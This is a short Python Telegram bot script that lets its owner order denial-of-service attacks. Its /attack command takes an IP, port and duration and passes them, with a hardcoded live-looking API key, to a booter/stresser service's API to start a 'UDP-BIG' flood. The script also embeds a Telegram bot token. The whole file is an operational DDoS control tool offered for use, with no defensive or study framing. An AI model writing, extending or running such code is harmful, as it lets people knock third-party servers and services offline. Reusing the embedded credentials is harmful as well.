import telebot
import time
import threading
import requests
import json

bot = telebot.TeleBot('6921680287:AAEf00gIRvZxLbI25MPCVilc_YNvEd2wXKk')
owner_id = "6281757332"

API_KEY = "sk_live_2003892d0f07f1bf1dae6fcef33678b73d0fdac68dcf0f3e71f1873de9b2a705"
METHOD = "UDP-BIG"

# Simple attack function without selenium
def send_attack(target, port, duration):
    try:
        url = f"https://satellitestress.st/api/v1/attack/start?key={API_KEY}&host={target}&port={port}&time={duration}&method={METHOD}"
        response = requests.get(url, timeout=30)
        return True, f"✅ Attack sent! Response: {response.status_code}"
    except Exception as e:
        return False, f"❌ Error: {str(e)}"

@bot.message_handler(commands=['attack'])
def handle_attack(message):
    user_id = str(message.chat.id)
    
    if user_id != owner_id:
        bot.reply_to(message, "❌ Not authorized!")
        return
    
    parts = message.text.split()
    if len(parts) != 4:
        bot.reply_to(message, "Usage: /attack <IP> <PORT> <TIME>\nExample: /attack 1.1.1.1 80 60")
        return
    
    target, port, duration = parts[1], parts[2], parts[3]
    
    bot.reply_to(message, f"🚀 Attacking {target}:{port} for {duration}s...")
    
    success, msg = send_attack(target, port, duration)
    bot.send_message(message.chat.id, msg)

@bot.message_handler(commands=['start'])
def start_cmd(message):
    bot.reply_to(message, "🔥 Bot Ready!\nUse: /attack IP PORT TIME")

print("Bot started!")
bot.polling()